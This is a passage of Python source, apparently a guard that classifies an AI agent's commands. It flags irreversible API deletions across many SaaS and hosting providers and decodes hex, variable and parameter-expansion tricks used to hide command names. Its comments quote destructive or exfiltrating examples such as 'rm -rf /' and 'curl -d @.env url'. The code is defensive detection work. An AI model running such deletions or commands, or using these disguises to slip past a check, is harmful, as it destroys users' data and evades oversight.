        # entityDelete/agentApplicationDelete
        # permanently delete application entities;
        # gate the mutation names in the POST body on
        # the pinned hosts (Linear/Monday GraphQL
        # precedent). Dashboard delete (undelete
        # exists), synthetics/condition/channel
        # deletes, NRQL queries, and reads stay
        # allowed.
        if hostname in ("api.newrelic.com",
                        "api.eu.newrelic.com") and (
                (delete and len(segments) == 3
                 and segments[:2] == ["v2",
                                      "alerts_policies"]
                 and segments[2].endswith(".json")
                 and segments[2][:-5].isdigit())
                or (method == "POST"
                    and segments == ["graphql"]
                    and re.search(
                        r"\b(?:entityDelete|"
                        r"agentApplicationDelete)\b",
                        stage))):
            return True
        # UptimeRobot/Pingdom/Checkly check delete
        # destroys the alerting object plus its
        # collected history irreversibly (Datadog
        # monitor precedent), so the exact terminal
        # forms gate on the pinned API hosts.
        # UptimeRobot legacy v2 is form POST:
        # deleteMonitor deletes, resetMonitor wipes
        # all stats for the monitor. Pingdom bulk
        # DELETE /checks gates only with the
        # delcheckids query marker (Drone remove=true
        # precedent). Pause/start, bulk pause PUT,
        # status-page/group/channel deletes, reads,
        # and generic-host shapes stay allowed.
        if hostname == "api.uptimerobot.com" and (
                (delete and len(segments) == 3
                 and segments[:2] == ["v3", "monitors"])
                or (method == "POST"
                    and segments in (["v2", "deleteMonitor"],
                                     ["v2", "resetMonitor"]))):
            return True
        if delete and hostname == "api.pingdom.com" \
                and segments[:3] == ["api", "3.1", "checks"] \
                and (len(segments) == 4
                     or (len(segments) == 3
                         and re.search(
                             r"(?<![\w-])delcheckids=",
                             query, re.I))):
            return True
        if delete and hostname == "api.checklyhq.com" \
                and len(segments) == 3 \
                and segments[:2] == ["v1", "checks"]:
            return True
        # SonarQube and SonarCloud project teardown
        # is API-only and SonarQube is self-hosted,
        # so no host pin exists: POST
        # /api/projects/delete deletes a project
        # with its analysis history irrecoverably,
        # and POST /api/projects/bulk_delete wipes
        # up to 1,000 matching projects. Sonar uses
        # POST, not DELETE, and the key rides in
        # the query or form body, so the terminal
        # path alone is the destructive verb. An
        # optional single web-context segment may
        # precede it (sonar.web.context). Quality
        # gate and profile deletes, branch and
        # analysis deletes, create, update_key,
        # visibility changes, and reads stay
        # allowed. Codecov has no documented API
        # delete form, so nothing gates there.
        if method == "POST" \
                and len(segments) in (3, 4) \
                and segments[-3:-1] == ["api",
                                        "projects"] \
                and segments[-1] in ("delete",
                                     "bulk_delete"):
            return True
        # incident.io catalog and schedule teardown
        # is API-only on api.incident.io: DELETE
        # /v3/catalog_types/<id> (and the deprecated
        # v2 form) archives a catalog type with all
        # its entries, POST
        # /v3/catalog_entries/actions/bulk_archive
        # archives up to 250 entries of one type in
        # one request, and DELETE /v2/schedules/<id>
        # archives an on-call schedule. The official
        # API reference documents no unarchive or
        # restore endpoint for types or schedules,
        # so the exact terminal forms gate. Single
        # catalog entry archive, escalation path,
        # incident role, severity, schedule override
        # and replica deletes, incident create and
        # edit, schedule create, update and preview,
        # reads, and the same shapes on a generic
        # host stay allowed. FireHydrant incident
        # archive is reversible and its service and
        # runbook delete paths are unverified, so
        # nothing gates there.
        if hostname == "api.incident.io" and (
                (delete and len(segments) == 3
                 and ((segments[0] in ("v2", "v3")
                       and segments[1]
                       == "catalog_types")
                      or segments[:2]
                      == ["v2", "schedules"]))
                or (method == "POST"
                    and segments
                    == ["v3", "catalog_entries",
                        "actions", "bulk_archive"])):
            return True
        # Rootly incident-management teardown is
        # API-only on api.rootly.com: DELETE
        # /v1/services/<id>, /v1/schedules/<id>
        # (schedule delete is permanent), and
        # /v1/escalation_policies/<id> remove the
        # service catalog and on-call estate, and
        # the June 2026 POST bulk_delete endpoints
        # for services, functionalities,
        # environments, and teams plus POST
        # /v1/catalogs/<id>/entities/bulk_delete
        # wipe up to 100 records per request, with
        # a managed_by mode that prunes every
        # record from one source. The exact
        # terminal forms gate. Single incident and
        # schedule-rotation-active-day deletes,
        # bulk_upsert, create, update, reads, and
        # the same shapes on a generic host stay
        # allowed. Blameless has no public
        # documented API, so nothing gates there.
        if hostname == "api.rootly.com" and (
                (delete and len(segments) == 3
                 and segments[0] == "v1"
                 and segments[1] in (
                     "services", "schedules",
                     "escalation_policies"))
                or (method == "POST" and (
                    (len(segments) == 3
                     and segments[0] == "v1"
                     and segments[1] in (
                         "services", "functionalities",
                         "environments", "teams")
                     and segments[2] == "bulk_delete")
                    or (len(segments) == 5
                        and segments[0] == "v1"
                        and segments[1] == "catalogs"
                        and segments[3:] == [
                            "entities",
                            "bulk_delete"])))):
            return True
        # Bugsnag and Rollbar error-tracking teardown
        # is API-only. On api.bugsnag.com and
        # api.bugsnag.smartbear.com (Data Access API
        # v2, with or without the /2 prefix), DELETE
        # /projects/<id> deletes the project with all
        # errors, events, and settings and kills the
        # notifier key, DELETE /organizations/<id>
        # deletes the org with all projects and
        # collaborators, and DELETE
        # /projects/<id>/errors deletes every error
        # in the project, documented irreversible
        # with no filters. On api.rollbar.com, DELETE
        # /api/1/project/<id> permanently deletes the
        # project with every item and occurrence and
        # kills its access tokens. The exact terminal
        # forms gate. Single error, event, and
        # occurrence deletes, api_key and auth_token
        # regeneration, collaborator, team,
        # saved-search, feature-flag, access-token,
        # and notification-rule deletes, item PATCH,
        # reads, and the same shapes on a generic
        # host stay allowed.
        if delete and hostname in (
                "api.bugsnag.com",
                "api.bugsnag.smartbear.com"):
            rest = segments[1:] if segments[:1] == ["2"] \
                else segments
            if (len(rest) == 2
                    and rest[0] in ("projects",
                                    "organizations")) \
                    or (len(rest) == 3
                        and rest[0] == "projects"
                        and rest[2] == "errors"):
                return True
        if delete and hostname == "api.rollbar.com" \
                and len(segments) == 4 \
                and segments[:3] == ["api", "1",
                                     "project"]:
            return True
        # Better Stack and Axiom observability
        # teardown is API-only. On
        # telemetry.betterstack.com, DELETE
        # /api/v7/sources/<id> deletes a telemetry
        # source permanently with its stored data
        # and child applications, and DELETE
        # /api/v5/collectors/<id> deletes a
        # collector plus its source and all its
        # data. On errors.betterstack.com, DELETE
        # /api/v4/applications/<id> deletes an
        # error-tracking application permanently
        # with stored data removed. On
        # *.betterstackcloud.com, DELETE
        # /v1/servers/<id> destroys a cloud server.
        # On api.axiom.co, DELETE
        # /v2/datasets/<id> permanently deletes a
        # dataset and all its data. The exact
        # terminal forms gate. Single monitor,
        # field, and other scoped deletes, routine
        # Axiom retention trims (a near-zero
        # maxDuration wipe is a known gap: body
        # inspection cannot yet tell it from a
        # routine trim), reads, and the same shapes
        # on a generic host stay allowed. Other
        # Better Stack cloud kinds stay ungated
        # until their exact DELETE paths are
        # verified from official cloud docs.
        if delete and (
                (hostname == "telemetry.betterstack.com"
                 and len(segments) == 4
                 and segments[:2] == ["api", "v7"]
                 and segments[2] == "sources")
                or (hostname
                    == "telemetry.betterstack.com"
                    and len(segments) == 4
                    and segments[:2] == ["api", "v5"]
                    and segments[2] == "collectors")
                or (hostname == "errors.betterstack.com"
                    and len(segments) == 4
                    and segments[:3]
                    == ["api", "v4", "applications"])
                or (hostname.endswith(
                        ".betterstackcloud.com")
                    and len(segments) == 3
                    and segments[:2] == ["v1", "servers"])
                or (hostname == "api.axiom.co"
                    and len(segments) == 3
                    and segments[:2]
                    == ["v2", "datasets"])):
            return True
        # Gandi domain teardown is API-only: DELETE
        # /v5/domain/domains/<domain> on api.gandi.net
        # deletes the domain registration (restricted
        # feature, but a real form an agent holding a
        # PAT could fire). Scoped subpath deletes
        # (dnskeys, glue hosts, tags, redirections,
        # LiveDNS records), reads, and the same shape
        # on a generic host stay allowed.
        if delete and hostname == "api.gandi.net" \
                and len(segments) == 4 \
                and segments[:3] == ["v5", "domain",
                                     "domains"]:
            return True
        # OVHcloud service teardown is API-only: on
        # the OVH API hosts (eu/ca.api.ovh.com,
        # api.us/eu.ovhcloud.com), under /1.0 or /v1,
        # DELETE /services/<id> deletes a service with
        # no confirmation step, and POST
        # /services/<id>/terminate (plus its confirm
        # and skipRetentionPeriod forms) and the
        # product-path terminate/confirmTermination
        # forms delete the service and its data.
        # Reads, display-name and renew-only updates,
        # DNS record deletes, and the same shapes on
        # a generic host stay allowed.
        if hostname.endswith(".api.ovh.com") \
                or hostname in ("api.us.ovhcloud.com",
                                "api.eu.ovhcloud.com"):
            ovh = segments[1:] if segments[:1] in (
                ["1.0"], ["v1"]) else segments
            if delete and len(ovh) == 2 \
                    and ovh[0] == "services":
                return True
            if method == "POST" and len(ovh) >= 3 \
                    and ovh[-1] in ("terminate",
                                    "confirmTermination"):
                return True
            if method == "POST" and len(ovh) == 4 \
                    and ovh[0] == "services" \
                    and ovh[2] == "terminate" \
                    and ovh[3] in ("confirm",
                                   "skipRetentionPeriod"):
                return True
        # Hostinger hosting teardown is API-only: on
        # developers.hostinger.com, DELETE
        # /api/hosting/v1/websites/<domain> permanently
        # removes the website with its files, databases,
        # and configuration, POST
        # /api/vps/v1/virtual-machines/<id>/recreate and
        # its managed-apps twin reinstall the OS and
        # delete snapshots, irreversibly losing all VM
        # data, and DELETE /api/gpu/v1/instances/<id>
        # destroys the whole GPU instance. Scoped
        # parked-domain, subdomain, cache, unlink,
        # snapshot, and backup deletes, one named Docker
        # project or managed app, stop and restart,
        # reads, Bluehost site deletion (portal only, no
        # documented API form), and the same shapes on a
        # generic host stay allowed.
        if hostname == "developers.hostinger.com":
            if delete and len(segments) == 5 \
                    and segments[:4] == ["api", "hosting",
                                         "v1", "websites"]:
                return True
            if method == "POST" and len(segments) == 6 \
                    and segments[0] == "api" \
                    and segments[1] in ("vps",
                                        "managed-apps") \
                    and segments[2:4] == ["v1",
                                          "virtual-machines"] \
                    and segments[5] == "recreate":
                return True
            if delete and len(segments) == 5 \
                    and segments[:4] == ["api", "gpu", "v1",
                                         "instances"]:
                return True
        # WP Engine and Kinsta managed WordPress
        # teardown is API-only: DELETE
        # /v1/sites/<id> on api.wpengineapi.com
        # deletes the site and all its installs,
        # DELETE /v1/installs/<id> permanently
        # deletes one install (own filesystem and
        # database) with no confirmation prompt,
        # DELETE /v2/sites/<id> on api.kinsta.com
        # permanently deletes the site with all
        # environments, files, and databases, and
        # DELETE /v2/sites/environments/<id>
        # permanently deletes one environment with
        # its files and database. Scoped domain
        # and backup deletes, cache purges, renames,
        # reads, SiteGround site deletion and
        # DreamHost website changes (no documented
        # API delete form; DreamHost websites are
        # read-only in its v1 API), and the same
        # shapes on a generic host stay allowed.
        if delete and hostname == "api.wpengineapi.com" \
                and len(segments) == 3 \
                and segments[0] == "v1" \
                and segments[1] in ("sites", "installs"):
            return True
        if delete and hostname == "api.kinsta.com" \
                and segments[:2] == ["v2", "sites"] \
                and (len(segments) == 3
                     or (len(segments) == 4
                         and segments[2]
                         == "environments")):
            return True
        # Pantheon and Pressable managed hosting
        # teardown is API-only: DELETE
        # /v1/sites/<id> on api.pantheon.io deletes
        # the site and all associated memberships,
        # DELETE /v1/sites/<id>/multidevs/<name>
        # deletes a whole multidev environment, and
        # DELETE /v1/sites/<id> on my.pressable.com
        # deletes the site (restorable only as a new
        # site for 14 days). Scoped domain, backup
        # schedule, edge-cache, and on-demand backup
        # deletes, reads, Flywheel site deletion (no
        # documented public API form; dashboard
        # only), and the same shapes on a generic
        # host stay allowed.
        if delete and hostname == "api.pantheon.io" \
                and segments[:2] == ["v1", "sites"] \
                and (len(segments) == 3
                     or (len(segments) == 5
                         and segments[3]
                         == "multidevs")):
            return True
        if delete and hostname == "my.pressable.com" \
                and len(segments) == 3 \
                and segments[:2] == ["v1", "sites"]:
            return True
        # Trello board teardown is API-only: DELETE
        # /1/boards/<id> on api.trello.com permanently
        # deletes the whole board with its lists, cards,
        # and attachments; boards have no trash or
        # soft-delete form, closing (PUT closed=true) is
        # the reversible archive. Card deletes, board
        # close and reopen, member and label deletes,
        # Basecamp project deletes (trash only, restorable
        # for weeks, no hard-delete API form), reads, and
        # the same path shape on a generic host stay
        # allowed.
        if delete and hostname == "api.trello.com" \
                and len(segments) == 3 \
                and segments[:2] == ["1", "boards"]:
            return True
        # Wrike space and folder teardown is API-only:
        # DELETE /api/v4/spaces/<id> and
        # /api/v4/folders/<id> on www.wrike.com
        # permanently delete the whole space or
        # folder/project estate with its tasks,
        # subfolders, and documents, irreversibly;
        # the recycle-bin move is the restorable form.
        # Single-task deletes, Smartsheet workspace,
        # folder, and sheet deletes (contained items
        # recoverable from Deleted Items for 30 days),
        # reads, and the same path shapes on a generic
        # host stay allowed.
        if delete and hostname == "www.wrike.com" \
                and len(segments) == 4 \
                and segments[:2] == ["api", "v4"] \
                and segments[2] in ("spaces", "folders"):
            return True
        # WSO2 API Manager teardown is API-only: DELETE
        # /api/am/publisher/<version>/apis/<apiId> deletes
        # that API with its revisions and subscriptions.
        # The publisher prefix is distinctive and WSO2 is
        # usually self-hosted, so this gates on any host.
        # Reads, scoped document deletes, and bare
        # /apis/<id> shapes stay allowed.
        if delete and len(segments) == 6 \
                and segments[:3] == ["api", "am", "publisher"] \
                and segments[4] == "apis":
            return True
        # Fastly service teardown is API-only: DELETE
        # /service/<service_id> on a fastly host deletes the
        # whole service with all its versions. Reads, cache
        # purges, version-scoped config deletes, and the same
        # path shape on a generic host stay allowed.
        if delete and len(segments) == 2 \
                and segments[0] == "service" \
                and "fastly" in labels:
            return True
        # Akamai property teardown is API-only: DELETE
        # /papi/v1/properties/<propertyId> or
        # /papi/v1/includes/<includeId> deletes the whole
        # property or include. The EdgeGrid hostname is
        # per-account, so the distinctive /papi/v1/ prefix
        # carries the check on any host. Reads and cancelling
        # a pending activation stay allowed.
        if delete and len(segments) == 4 \
                and segments[:2] == ["papi", "v1"] \
                and segments[2] in ("properties", "includes"):
            return True
        # Imperva site teardown is API-only: POST
        # /api/prov/v1/sites/delete (v1 form, site_id in the
        # body) and DELETE /sites-mgmt/v3/sites/<siteId> on
        # an imperva host remove the site from protection.
        # Reads, site config, scoped domain deletes, and the
        # bare /v3/sites shape on a generic host stay allowed.
        if "imperva" in labels and (
                (method == "POST" and segments == ["api", "prov",
                                                   "v1", "sites",
                                                   "delete"])
                or (delete and len(segments) == 4
                    and segments[:3] == ["sites-mgmt", "v3",
                                         "sites"])):
            return True
        # BunnyCDN zone teardown is API-only: DELETE
        # /pullzone/<id>, /storagezone/<id> (linked pull
        # zones go too by default), and /dnszone/<id> on a
        # bunny host delete the whole zone. Reads, cache
        # purges, scoped edge-rule/record deletes, storage
        # file deletes, and the same path shapes on a
        # generic host stay allowed.
        if delete and len(segments) == 2 \
                and segments[0] in ("pullzone", "storagezone",
                                    "dnszone") \
                and "bunny" in labels:
            return True
        # KeyCDN zone teardown is API-only: DELETE
        # /zones/<zone_id>.json on a keycdn host deletes
        # the whole zone. Cache purges use DELETE too
        # (/zones/purgeurl/<id>.json and the purgetag
        # form) and stay allowed, as do reads, scoped
        # alias deletes, and the same shape on a generic
        # host.
        if delete and len(segments) == 2 \
                and segments[0] == "zones" \
                and segments[1].endswith(".json") \
                and "keycdn" in labels:
            return True
        # Gcore CDN resource teardown is API-only: DELETE
        # /cdn/resources/<id> on a gcore host deletes the
        # whole CDN resource. Reads, scoped rule deletes
        # under the resource, and the same path shape on a
        # generic host stay allowed.
        if delete and len(segments) == 3 \
                and segments[:2] == ["cdn", "resources"] \
                and "gcore" in labels:
            return True
        # CDN77 resource teardown is API-only: DELETE
        # /v3/cdn/<id> on a cdn77 host deletes the whole
        # CDN resource. Reads, cache purge jobs, and the
        # same path shape on a generic host stay allowed.
        if delete and len(segments) == 3 \
                and segments[:2] == ["v3", "cdn"] \
                and "cdn77" in labels:
            return True
        # Cloudflare ruleset teardown is API-only: DELETE
        # /client/v4/accounts/<id>/rulesets/<ruleset_id>
        # and the zones form on a cloudflare host delete
        # every version of the ruleset, which can carry
        # the whole zone WAF. Single-rule and
        # single-version deletes, dry_run previews, reads,
        # and the same shapes on a generic host stay
        # allowed.
        if delete and len(segments) == 6 \
                and segments[:2] == ["client", "v4"] \
                and segments[2] in ("accounts", "zones") \
                and segments[4] == "rulesets" \
                and "dry_run=true" not in query.lower() \
                and "cloudflare" in labels:
            return True
        # Dgraph: POST /alter with drop_all or drop_op DATA
        # wipes the stored data; a schema alter stays allowed.
        if method == "POST" and segments == ["alter"] \
                and shaped("8080", "dgraph") \
                and _DGRAPH_DROP_RE.search(stage):
            return True
    return False


def _sql_wipe(text: str) -> bool:
    for stmt in text.split(";"):
        if _SQL_TRUNCATE_RE.search(stmt):
            return True
        if (_SQL_DELETE_FROM_RE.search(stmt)
                or _SQL_DELETE_MULTI_RE.search(stmt)) and \
                not _SQL_LIMIT_RE.search(stmt) and (
                not _SQL_WHERE_RE.search(stmt)
                or _SQL_WHERE_TRUE_RE.search(stmt + ";")):
            return True
    return False


def _is_system_path(path: str) -> bool:
    return path in ("/etc", "/boot", "/bin", "/sbin") or \
        path.startswith(_SYSTEM_FILE_DIRS)
# Wrappers whose first positional argument is not the command:
# `flock /tmp/lock cmd`, `chroot /newroot cmd`.
_WRAPPER_POSITIONAL_SKIP = {"flock", "chroot"}
# Environment/tool runners: `uv run rm -rf /`, `conda run -n base
# aws ...`, `mise exec -- curl ...` run the named command in a
# managed environment, so the runner and its verb are not the
# command. Only the run/exec verb forms strip; install/publish/
# sync forms keep their own rules. Package runners (npx, uvx,
# bunx) are not here: their positional is a package name, not a
# local command. Script runners (npm run, make, just) are not
# here either: their positional is a script/task name.
_RUNNER_VERBS = {
    "uv": {"run"}, "poetry": {"run"}, "pipenv": {"run"},
    "pdm": {"run"}, "hatch": {"run"}, "rye": {"run"},
    "conda": {"run"}, "mamba": {"run"}, "micromamba": {"run"},
    "volta": {"run"}, "rustup": {"run"},
    "mise": {"exec", "x"}, "asdf": {"exec"}, "direnv": {"exec"},
    "pyenv": {"exec"}, "rbenv": {"exec"}, "nodenv": {"exec"},
    "jenv": {"exec"}, "fnm": {"exec"}, "nvm": {"exec"},
    "bundle": {"exec"}, "gem": {"exec"}, "npm": {"exec"},
    "yarn": {"exec"}, "pnpm": {"exec"},
}
# Flags before the verb that eat the next token (`poetry -C dir
# run ...`, `pnpm --filter pkg exec ...`).
_RUNNER_GLOBAL_VALUE_FLAGS = {
    "uv": {"--directory", "--project", "--cache-dir",
           "--config-file"},
    "poetry": {"-C", "--directory"},
    "pdm": {"-p", "--project"},
    "hatch": {"-e", "--env"},
    "mise": {"-C", "--cd", "-E", "--env"},
    "npm": {"--prefix"},
    "pnpm": {"-C", "--dir", "--filter"},
    "yarn": {"--cwd"},
    "bundle": {"--gemfile"},
    "micromamba": {"-r", "--root-prefix"},
}
# Flags after the verb that eat the next token; boolean flags
# are skipped without eating. Attached forms (`-nbase`,
# `--name=base`) never eat.
_RUNNER_VALUE_FLAGS = {
    "uv": {"--with", "--with-editable", "--python", "-p",
           "--project", "--directory", "--package", "--extra",
           "--group", "--index", "--default-index",
           "--index-url", "--extra-index-url", "--find-links",
           "--python-platform", "--env-file", "--config-file",
           "--cache-dir"},
    "pipenv": {"--python"},
    "pdm": {"--venv"},
    "hatch": {"-e", "--env"},
    "conda": {"-n", "--name", "-p", "--prefix", "--cwd"},
    "mamba": {"-n", "--name", "-p", "--prefix", "--cwd"},
    "micromamba": {"-n", "--name", "-p", "--prefix", "--cwd",
                   "-r", "--root-prefix"},
    "volta": {"--node", "--yarn", "--npm", "--pnpm"},
    "fnm": {"--using"},
    "npm": {"-p", "--package", "--node-options"},
    "pnpm": {"--filter"},
    "mise": {"-C", "--cd", "-E", "--env"},
}
# Runners whose first positional after the verb is not the
# command: `direnv exec <dir> cmd`, `rustup run <toolchain> cmd`.
_RUNNER_POSITIONAL_SKIP = {"direnv", "rustup"}


def _decode_ansi_c(cmd: str) -> str:
    """$'\\x72\\x6d' and $'\\162\\155' -> rm, so hex spelling cannot hide
    a command name from the rules below."""
    def repl(m: re.Match) -> str:
        body = m.group(1)
        body = re.sub(r"\\x([0-9a-fA-F]{1,2})",
                      lambda h: chr(int(h.group(1), 16)), body)
        body = re.sub(r"\\([0-7]{1,3})",
                      lambda o: chr(int(o.group(1), 8) & 0xFF), body)
        return (body.replace("\\n", "\n").replace("\\t", "\t")
                    .replace("\\\\", "\\").replace("\\'", "'"))
    return re.sub(r"\$'((?:[^'\\]|\\.)*)'", repl, cmd)


_ASSIGN_VALUE = r"('[^']*'|\"[^\"]*\"|[^\s;&|]+)"


def _unquote(value: str) -> str:
    if len(value) >= 2 and value[0] == value[-1] and value[0] in "'\"":
        return value[1:-1]
    return value


def _word_tokens(text: str) -> list[str]:
    try:
        return shlex.split(text, posix=True)
    except ValueError:
        return text.replace("'", " ").replace('"', " ").split()


def _glob_re(pattern: str) -> str:
    """Shell glob (for ${x#pat} and friends) as a regex body."""
    out = []
    i = 0
    while i < len(pattern):
        ch = pattern[i]
        if ch == "*":
            out.append(".*")
        elif ch == "?":
            out.append(".")
        elif ch == "[" and i + 1 < len(pattern):
            j = pattern.find("]", i + 1)
            if j > i + 1:
                body = pattern[i + 1:j]
                if body.startswith("!"):
                    body = "^" + body[1:]
                out.append("[" + body.replace("\\", "\\\\") + "]")
                i = j
            else:
                out.append(re.escape(ch))
        else:
            out.append(re.escape(ch))
        i += 1
    return "".join(out)


def _expand_assignments(cmd: str) -> str:
    """a=rm; $a -rf / and x='rm -rf /'; eval $x collapse to plain text.

    Only literal values spelled in the same command are expanded;
    $HOME and friends are left alone. The assignment builtins spell
    the same thing (export/declare/local/readonly/typeset a=rm), and
    so do the other ways a shell puts a literal word in a variable:
    a+=rl, arrays (a=(curl); ${a[0]}, "${a[@]}"), positional
    parameters (set -- curl; $1, "$@"), loop variables (for c in
    ls curl; do $c ...; done), read/printf -v/mapfile from a
    here-string, namerefs (declare -n r=x), and parameter expansion
    itself (${x:-curl}, ${x:0:4}, ${x/x/l}, ${x,,}, ${!y}). A
    default/alternate word is expanded even when the variable might
    be set from the environment: ${x:-curl} in command position can
    run curl, so the classifier judges that spelling. Mentions stay
    mentions: echo ${x:-curl} expands to echo curl, still local.
    """
    assigns: dict[str, str] = {}
    arrays: dict[str, list[str]] = {}
    multi: dict[str, list[str]] = {}
    namerefs: dict[str, str] = {}
    positional: Optional[list[str]] = None

    def record(name: str, value: str) -> None:
        value = _unquote(value)
        # PATH=$PATH:/x refers to the old value; expanding it would
        # only grow the string, never reveal a command name.
        if not re.search(r"\$\{?" + name + r"\b", value):
            assigns[name] = value

    # Plain and append assignments: a=curl, a+=rl.
    for m in re.finditer(
            r"(?:^|[;&|\n]\s*)([A-Za-z_]\w*)(\+)?=" + _ASSIGN_VALUE, cmd):
        name, append, value = m.group(1), m.group(2), m.group(3)
        if value.startswith("("):
            continue  # array form, handled below
        if append:
            if name in assigns:
                assigns[name] += _unquote(value)
            elif arrays.get(name):
                arrays[name][0] += _unquote(value)
                assigns[name] = arrays[name][0]
        else:
            record(name, value)
    # Arrays: a=(curl wget), a+=(curl), a[1]=curl, declare -a a=(...).
    for m in re.finditer(
            r"(?:^|[;&|\n]\s*)(?:(?:export|declare|local|readonly|"
            r"typeset)(?:\s+-[A-Za-z]+)*\s+)?([A-Za-z_]\w*)(\+)?="
            r"\(([^)]*)\)", cmd):
        values = _word_tokens(m.group(3))
        if m.group(2):
            arrays.setdefault(m.group(1), []).extend(values)
        else:
            arrays[m.group(1)] = values
        if arrays[m.group(1)]:
            assigns[m.group(1)] = arrays[m.group(1)][0]
    for m in re.finditer(
            r"(?:^|[;&|\n]\s*)([A-Za-z_]\w*)\[(-?\d+)\](\+)?="
            + _ASSIGN_VALUE, cmd):
        name, idx = m.group(1), int(m.group(2))
        arr = arrays.setdefault(name, [])
        while len(arr) <= idx:
            arr.append("")
        if m.group(3):
            arr[idx] += _unquote(m.group(4))
        else:
            arr[idx] = _unquote(m.group(4))
        if arr and arr[0]:
            assigns[name] = arr[0]
    # Assignment builtins; -n makes a nameref, not a value.
    for m in re.finditer(
            r"(?:^|[;&|\n]\s*)(?:export|declare|local|readonly|typeset)"
            r"((?:\s+-[A-Za-z]+)*)\s+"
            r"((?:[A-Za-z_]\w*=" + _ASSIGN_VALUE + r"\s*)+)", cmd):
        flags = m.group(1)
        for pair in re.finditer(
                r"([A-Za-z_]\w*)=" + _ASSIGN_VALUE, m.group(2)):
            if pair.group(2).startswith("("):
                continue
            if re.search(r"-[A-Za-z]*n", flags):
                namerefs[pair.group(1)] = _unquote(pair.group(2))
            else:
                record(pair.group(1), pair.group(2))
    # printf -v c curl and printf -v c '%s' curl.
    for m in re.finditer(
            r"(?:^|[;&|\n]\s*)printf\s+(?:-[A-Za-z]+\s+)*-v\s+"
            r"([A-Za-z_]\w*)\s+([^\n;&|]+)", cmd):
        tokens = _word_tokens(m.group(2))
        if not tokens:
            continue
        if len(tokens) >= 2 and "%" in tokens[0]:
            rest = iter(tokens[1:])
            value = re.sub(r"%[sbq]",
                           lambda _m: next(rest, ""), tokens[0])
            value = value.replace("%%", "%")
        else:
            value = tokens[0]
        record(m.group(1), value.replace("\\n", " ").strip())
    # read c <<<curl, read a b <<<"curl -d", while read c; do ...
    # done <<<curl, read c <<EOF ... EOF, read -a a <<<"curl wget".
    done_herestring = re.search(
        r"\bdone\s*<<<\s*('[^']*'|\"[^\"]*\"|\S+)", cmd)
    for m in re.finditer(
            r"(?:^|[;&|\n]\s*)(?:while\s+|until\s+)?(?:IFS=\S+\s+)?"
            r"read\s+([^\n;&|]+)", cmd):
        rest = m.group(1)
        value = ""
        hs = re.search(r"<<<\s*('[^']*'|\"[^\"]*\"|\S+)", rest)
        if hs:
            value = _unquote(hs.group(1))
        elif done_herestring:
            value = _unquote(done_herestring.group(1))
        else:
            hd = re.search(r"<<-?\s*'?(\w+)'?\s*\n(.*?)\n\1\b",
                           cmd[m.start():], re.DOTALL)
            if hd:
                value = hd.group(2).strip().splitlines()[0] \
                    if hd.group(2).strip() else ""
        if not value:
            continue
        names: list[str] = []
        array_name = ""
        tokens = _word_tokens(re.sub(r"<<<.*$", "", rest))
        i = 0
        while i < len(tokens):
            tok = tokens[i]
            if tok == "-a" and i + 1 < len(tokens):
                array_name = tokens[i + 1]
                i += 2
            elif tok.startswith("-") and len(tok) > 1:
                # Value flags eat the next token (-p prompt, ...).
                if any(c in tok[1:] for c in "ptnNduie") \
                        and tok[-1] in "ptnNduie":
                    i += 1
                i += 1
            elif re.fullmatch(r"[A-Za-z_]\w*", tok):
                names.append(tok)
                i += 1
            else:
                i += 1
        words = value.split()
        if array_name:
            arrays[array_name] = words
            if words:
                assigns[array_name] = words[0]
        for j, name in enumerate(names):
            if j == len(names) - 1:
                record(name, " ".join(words[j:]))
            elif j < len(words):
                record(name, words[j])
    # mapfile -t a <<<curl / readarray a <<<"curl wget".
    for m in re.finditer(
            r"(?:^|[;&|\n]\s*)(?:mapfile|readarray)\s+([^\n;&|]+)",
            cmd):
        rest = m.group(1)
        hs = re.search(r"<<<\s*('[^']*'|\"[^\"]*\"|\S+)", rest)
        if not hs:
            continue
        name = "MAPFILE"
        tokens = _word_tokens(re.sub(r"<<<.*$", "", rest))
        i = 0
        while i < len(tokens):
            tok = tokens[i]
            if tok.startswith("-") and len(tok) > 1:
                if tok[-1] in "dnOsucC":
                    i += 1
                i += 1
            elif re.fullmatch(r"[A-Za-z_]\w*", tok):
                name = tok
                i += 1
            else:
                i += 1
        values = _unquote(hs.group(1)).split()
        arrays[name] = values
        if values:
            assigns[name] = values[0]
    # Loop variables: for c in ls curl; do $c ...; done. Every
    # listed word reaches command position on some iteration.
    for m in re.finditer(
            r"\b(?:for|select)\s+([A-Za-z_]\w*)\s+in\s+"
            r"([^\n;]+?)(?:;|\n|\bdo\b)", cmd):
        words = [w for w in _word_tokens(m.group(2)) if w != "do"]
        if words:
            multi[m.group(1)] = words
    # Positional parameters: set -- curl -d @.env url; "$@".
    for m in re.finditer(
            r"(?:^|[;&|\n]\s*)(set|shift)\b[ \t]*([^\n;&|]*)", cmd):
        tokens = _word_tokens(m.group(2))
        if m.group(1) == "shift":
            if positional is not None:
                n = int(tokens[0]) if tokens and tokens[0].isdigit() \
                    else 1
                positional = positional[n:]
        elif tokens and tokens[0] == "--":
            positional = tokens[1:]
        elif tokens and not tokens[0].startswith(("-", "+")):
            positional = tokens
    for ref, target in namerefs.items():
        if target in assigns:
            assigns[ref] = assigns[target]
        if target in arrays:
            arrays[ref] = arrays[target]
    for name, words in list(multi.items()):
        if len(words) == 1:
            assigns[name] = words[0]

    def scalar(name: str) -> Optional[str]:
        if name in assigns:
            return assigns[name]
        if arrays.get(name):
            return arrays[name][0]
        return None

    def param_value(inside: str) -> Optional[str]:
        """Value of one ${...} body, or None to leave it spelled."""
        if inside.startswith("#") and len(inside) > 1:
            rest = inside[1:]
            arr = re.fullmatch(r"([A-Za-z_]\w*)\[[@*]\]", rest)
            if arr:
                return str(len(arrays.get(arr.group(1), []))) \
                    if arr.group(1) in arrays else None
            if rest in ("@", "*"):
                return str(len(positional)) \
                    if positional is not None else None
            value = scalar(rest) if re.fullmatch(
                r"[A-Za-z_]\w*", rest) else None
            return str(len(value)) if value is not None else None
        if inside.startswith("!"):
            target = scalar(inside[1:].split("[")[0])
            if target is None:
                return None
            return scalar(target)
        m = re.match(r"([A-Za-z_]\w*|\d+|@|\*)(.*)$", inside,
                     re.DOTALL)
        if not m:
            return None
        name, rest = m.group(1), m.group(2)
        if name in ("@", "*"):
            base = " ".join(positional) \
                if positional is not None else None
            values = positional
        elif name.isdigit():
            idx = int(name) - 1
            base = positional[idx] if positional is not None \
                and 0 <= idx < len(positional) else None
            values = None
        else:
            base = scalar(name)
            values = arrays.get(name)
        bracket = re.match(r"\[(-?\d+|@|\*)\](.*)$", rest, re.DOTALL)
        if bracket:
            key, rest = bracket.group(1), bracket.group(2)
            if key in ("@", "*"):
                base = " ".join(values) if values is not None else None
            elif values is not None:
                idx = int(key)
